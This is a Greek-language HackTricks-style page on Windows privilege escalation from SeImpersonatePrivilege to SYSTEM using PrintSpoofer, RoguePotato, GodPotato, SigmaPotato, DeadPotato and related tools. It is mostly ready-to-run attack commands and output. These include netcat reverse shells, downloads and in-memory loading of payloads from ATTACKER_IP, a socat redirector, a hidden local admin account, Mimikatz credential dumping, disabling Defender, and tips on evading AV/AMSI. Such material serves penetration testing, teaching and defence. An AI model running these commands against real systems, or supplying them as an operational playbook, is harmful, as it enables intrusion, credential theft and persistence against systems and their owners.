# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **Το JuicyPotato δεν λειτουργεί** στα Windows Server 2019 και στις εκδόσεις Windows 10 build 1809 και μεταγενέστερες. Ωστόσο, [**το PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**το RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**το SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**το GodPotato**](https://github.com/BeichenDream/GodPotato), [**το EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**το DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) μπορούν να χρησιμοποιηθούν για να **αξιοποιήσουν τα ίδια δικαιώματα και να αποκτήσουν πρόσβαση επιπέδου `NT AUTHORITY\SYSTEM`** . Αυτή η [ανάρτηση ιστολογίου](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) αναλύει διεξοδικά το εργαλείο `PrintSpoofer`, το οποίο μπορεί να χρησιμοποιηθεί για την κατάχρηση δικαιωμάτων πλαστοπροσωπίας σε συστήματα Windows 10 και Server 2019, όπου το JuicyPotato δεν λειτουργεί πλέον.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Μια σύγχρονη εναλλακτική λύση που συντηρείται συχνά το 2024–2025 είναι το SigmaPotato (ένα fork του GodPotato), το οποίο προσθέτει χρήση reflection στη μνήμη/.NET και διευρυμένη υποστήριξη λειτουργικών συστημάτων. Δείτε παρακάτω μια σύντομη περιγραφή χρήσης και το αποθετήριο στην ενότητα Αναφορές.

Σχετικές σελίδες για το υπόβαθρο και τις μη αυτόματες τεχνικές:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Απαιτήσεις και συνήθη προβλήματα

Όλες οι παρακάτω τεχνικές βασίζονται στην κατάχρηση μιας προνομιούχας υπηρεσίας που υποστηρίζει πλαστοπροσωπία, από περιβάλλον που διαθέτει ένα από τα εξής δικαιώματα:

- SeImpersonatePrivilege (το συνηθέστερο) ή SeAssignPrimaryTokenPrivilege
- Δεν απαιτείται υψηλό επίπεδο ακεραιότητας, αν το διακριτικό διαθέτει ήδη SeImpersonatePrivilege (όπως συμβαίνει συνήθως με πολλούς λογαριασμούς υπηρεσιών, όπως οι IIS AppPool, MSSQL κ.λπ.)

Γρήγορος έλεγχος δικαιωμάτων:

```cmd
whoami /priv | findstr /i impersonate
```

Λειτουργικές σημειώσεις:

- Αν το κέλυφός σας εκτελείται με περιορισμένο διακριτικό που δεν διαθέτει SeImpersonatePrivilege (κάτι συνηθισμένο για τις υπηρεσίες Local Service/Network Service σε ορισμένα περιβάλλοντα), επαναφέρετε τα προεπιλεγμένα δικαιώματα του λογαριασμού με το FullPowers και, στη συνέχεια, εκτελέστε ένα Potato. Παράδειγμα: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Το διακριτικό μιας διεργασίας μπορεί να έχει λιγότερα δικαιώματα από ένα άλλο διακριτικό για τον ίδιο λογαριασμό υπηρεσίας ή την ίδια περίοδο σύνδεσης. Σε ορισμένες διαμορφώσεις, ένας πελάτης named pipe στην ίδια περίοδο σύνδεσης μπορεί να εκθέσει διαφορετικό διακριτικό με SeImpersonatePrivilege, αλλά το ρυθμισμένο `RequiredPrivileges` της υπηρεσίας και το `whoami /priv` περιγράφουν διαφορετικά πράγματα και δεν αποδεικνύουν ότι υπάρχει διαθέσιμο τέτοιο διακριτικό. Επαληθεύστε το πραγματικό διακριτικό προτού εξετάσετε μια διαδρομή πλαστοπροσωπίας.
- Το PrintSpoofer χρειάζεται να εκτελείται η υπηρεσία Print Spooler και να είναι προσβάσιμη μέσω του τοπικού τελικού σημείου RPC (spoolss). Σε ενισχυμένα περιβάλλοντα όπου η υπηρεσία Spooler είναι απενεργοποιημένη μετά το PrintNightmare, προτιμήστε τα RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- Το RoguePotato απαιτεί έναν προσβάσιμο επιλυτή OXID στη θύρα TCP/135. Αν η εξερχόμενη κίνηση είναι αποκλεισμένη, χρησιμοποιήστε ανακατεύθυνση/προώθηση θύρας (δείτε το παρακάτω παράδειγμα). Ελέγξτε τις σημαίες που υποστηρίζει η έκδοση που χρησιμοποιείτε.
- Τα EfsPotato/SharpEfsPotato εκμεταλλεύονται το MS-EFSR· αν έχει αποκλειστεί ένας αγωγός, δοκιμάστε εναλλακτικούς αγωγούς (lsarpc, efsrpc, samr, lsass, netlogon).
- Το σφάλμα 0x6d3 κατά το RpcBindingSetAuthInfo συνήθως υποδεικνύει άγνωστη/μη υποστηριζόμενη υπηρεσία ελέγχου ταυτότητας RPC· δοκιμάστε διαφορετικό αγωγό/μέσο μεταφοράς ή βεβαιωθείτε ότι εκτελείται η υπηρεσία προορισμού.
- Τα fork «όλα σε ένα», όπως το DeadPotato, περιλαμβάνουν πρόσθετες μονάδες ωφέλιμου φορτίου (Mimikatz/SharpHound/απενεργοποίηση Defender) που εγγράφουν στον δίσκο· αναμένετε υψηλότερη πιθανότητα εντοπισμού από EDR σε σύγκριση με τις λιτές αρχικές εκδόσεις.

## <span class="translation-source-anchor" id="quick-demo"></span>Γρήγορη επίδειξη

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Μπορείτε να χρησιμοποιήσετε το -i για να ξεκινήσετε μια διαδραστική διεργασία στην τρέχουσα κονσόλα ή το -c για να εκτελέσετε μια εντολή σε μία γραμμή.
- Απαιτείται η υπηρεσία Spooler. Αν είναι απενεργοποιημένη, αυτό θα αποτύχει.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

Στη [χρήση του upstream](https://github.com/antonioCoco/RoguePotato#usage), το `-e` καθορίζει την εντολή, το `-l` επιλέγει τη θύρα του τοπικού resolver και το προαιρετικό `-c` επιλέγει ένα CLSID. Αν η ενεργοποίηση COM ξεκινήσει μια υπηρεσία της οποίας η διαδρομή εκτελέσιμου αρχείου είχε ήδη τροποποιηθεί, αυτή η υπηρεσία μπορεί να εκτελέσει την αλλαγμένη εντολή της ανεξάρτητα από την πλαστοπροσωπία διακριτικού· ελέγξτε τη διαμόρφωση της υπηρεσίας προτού αποδώσετε την παρατηρούμενη εκτέλεση ως SYSTEM σε αυτήν την τεχνική.

Αν η εξερχόμενη θύρα 135 είναι αποκλεισμένη, ανακατευθύνετε τον resolver OXID μέσω socat στον ανακατευθυντή σας:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

Το PrintNotifyPotato είναι μια νεότερη τεχνική κατάχρησης COM, που κυκλοφόρησε στα τέλη του 2022 και στοχεύει την υπηρεσία **PrintNotify** αντί για τις Spooler/BITS. Το δυαδικό αρχείο δημιουργεί ένα στιγμιότυπο του διακομιστή COM PrintNotify, αντικαθιστά ένα ψεύτικο `IUnknown` και, στη συνέχεια, ενεργοποιεί μια προνομιακή επανάκληση μέσω του `CreatePointerMoniker`. Όταν η υπηρεσία PrintNotify (που εκτελείται ως **SYSTEM**) συνδέεται ξανά, η διεργασία αντιγράφει το επιστρεφόμενο διακριτικό και εκκινεί το παρεχόμενο ωφέλιμο φορτίο με πλήρη δικαιώματα.<sup>[[13]](#references)</sup>

Βασικές επιχειρησιακές σημειώσεις:

* Λειτουργεί σε Windows 10/11 και Windows Server 2012–2022, εφόσον είναι εγκατεστημένη η υπηρεσία Print Workflow/PrintNotify (υπάρχει ακόμη και όταν το παλαιότερο Spooler είναι απενεργοποιημένο μετά το PrintNightmare).
* Απαιτείται το περιβάλλον εκτέλεσης της κλήσης να διαθέτει το **SeImpersonatePrivilege** (συνήθως ισχύει για λογαριασμούς υπηρεσιών IIS APPPOOL, MSSQL και προγραμματισμένων εργασιών).
* Δέχεται είτε απευθείας εντολή είτε διαδραστική λειτουργία, ώστε να μπορείτε να παραμείνετε στην αρχική κονσόλα. Παράδειγμα:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Επειδή βασίζεται αποκλειστικά στο COM, δεν απαιτούνται ακροατές επώνυμων διοχετεύσεων ή εξωτερικοί ανακατευθυντές, γεγονός που το καθιστά άμεσο υποκατάστατο σε κεντρικούς υπολογιστές όπου το Defender αποκλείει τη σύνδεση RPC του RoguePotato.

Φορείς όπως η Ink Dragon εκτελούν το PrintNotifyPotato αμέσως μετά την απόκτηση RCE μέσω ViewState στο SharePoint, για να μεταβούν από τη διεργασία εργασίας `w3wp.exe` σε SYSTEM πριν εγκαταστήσουν το ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Συμβουλή: Αν αποτύχει μία διοχέτευση ή την αποκλείσει το EDR, δοκιμάστε τις άλλες υποστηριζόμενες διοχετεύσεις:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Λειτουργεί σε Windows 8/8.1–11 και Server 2012–2022 όταν είναι διαθέσιμο το SeImpersonatePrivilege.
- Χρησιμοποιήστε το δυαδικό αρχείο που αντιστοιχεί στο εγκατεστημένο περιβάλλον εκτέλεσης (π.χ. το `GodPotato-NET4.exe` σε σύγχρονο Server 2022).
- Αν το αρχικό primitive εκτέλεσής σας είναι ένα webshell/UI με σύντομα χρονικά όρια, αποθηκεύστε το payload ως script και ζητήστε από το GodPotato να το εκτελέσει αντί για μια μεγάλη ενσωματωμένη εντολή.<sup>[[12]](#references)</sup>

Γρήγορο μοτίβο αποθήκευσης από εγγράψιμο webroot του IIS:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![εικόνα](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

Το DCOMPotato παρέχει δύο παραλλαγές που στοχεύουν αντικείμενα DCOM υπηρεσιών με προεπιλεγμένο επίπεδο RPC_C_IMP_LEVEL_IMPERSONATE. Δημιουργήστε ή χρησιμοποιήστε τα παρεχόμενα δυαδικά αρχεία και εκτελέστε την εντολή σας:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (ενημερωμένο fork του GodPotato)

Το SigmaPotato προσθέτει σύγχρονες ευκολίες, όπως εκτέλεση στη μνήμη μέσω .NET reflection και βοηθητικό πρόγραμμα PowerShell reverse shell.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Πρόσθετα προνόμια στις εκδόσεις 2024–2025 (v1.2.x):
- Ενσωματωμένη σημαία reverse shell `--revshell` και κατάργηση του ορίου των 1024 χαρακτήρων του PowerShell, ώστε να μπορείτε να εκτελείτε μεγάλα payload που παρακάμπτουν το AMSI μονομιάς.
- Σύνταξη φιλική προς το Reflection (`[SigmaPotato]::Main()`), καθώς και ένα στοιχειώδες τέχνασμα αποφυγής AV μέσω του `VirtualAllocExNuma()` για να παραπλανώνται απλές ευρετικές μέθοδοι.
- Ξεχωριστό `SigmaPotatoCore.exe`, μεταγλωττισμένο για .NET 2.0, για περιβάλλοντα PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (ανανεωμένη έκδοση του GodPotato του 2024 με modules)

Το DeadPotato διατηρεί την αλυσίδα πλαστοπροσωπίας OXID/DCOM του GodPotato, αλλά ενσωματώνει βοηθητικά εργαλεία μετά την εκμετάλλευση, ώστε οι χειριστές να μπορούν να αποκτήσουν αμέσως δικαιώματα SYSTEM και να εκτελέσουν ενέργειες διατήρησης πρόσβασης/συλλογής χωρίς πρόσθετα εργαλεία.<sup>[[15]](#references)</sup>

Συνήθεις λειτουργικές μονάδες (απαιτούν όλες το SeImpersonatePrivilege):

- `-cmd "<cmd>"` — εκκίνηση οποιασδήποτε εντολής ως SYSTEM.
- `-rev <ip:port>` — γρήγορο reverse shell.
- `-newadmin user:pass` — δημιουργία τοπικού διαχειριστή για διατήρηση πρόσβασης.
- `-mimi sam|lsa|all` — απόθεση και εκτέλεση του Mimikatz για εξαγωγή διαπιστευτηρίων (εγγράφει στον δίσκο και είναι θορυβώδες).
- `-sharphound` — εκτέλεση συλλογής SharpHound ως SYSTEM.
- `-defender off` — απενεργοποίηση της προστασίας πραγματικού χρόνου του Defender (πολύ θορυβώδες).

Παραδείγματα μονογραμμικών εντολών:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Επειδή περιλαμβάνει επιπλέον δυαδικά αρχεία, αναμένετε περισσότερες επισημάνσεις από AV/EDR· χρησιμοποιήστε το πιο ελαφρύ GodPotato/SigmaPotato όταν προέχει η απόκρυψη.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [PrintSpoofer – Κατάχρηση δικαιωμάτων πλαστοπροσωπίας στα Windows 10 και Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Όχι πια JuicyPotato; Παλιές ιστορίες, καλώς ήρθες RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Επαναφορά προεπιλεγμένων δικαιωμάτων διακριτικού για λογαριασμούς υπηρεσιών](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — διαρροή NTLM μέσω WMP → σύνδεσμος διακλάδωσης NTFS προς τον ριζικό κατάλογο του ιστού για RCE → FullPowers + GodPotato για SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — μακροεντολή LibreOffice → webshell IIS → GodPotato για SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Μέσα στον Ink Dragon: Αποκάλυψη του δικτύου αναμετάδοσης και της εσωτερικής λειτουργίας μιας μυστικής επιθετικής επιχείρησης](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – Ανασχεδιασμός του GodPotato με ενσωματωμένες μονάδες post-ex](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
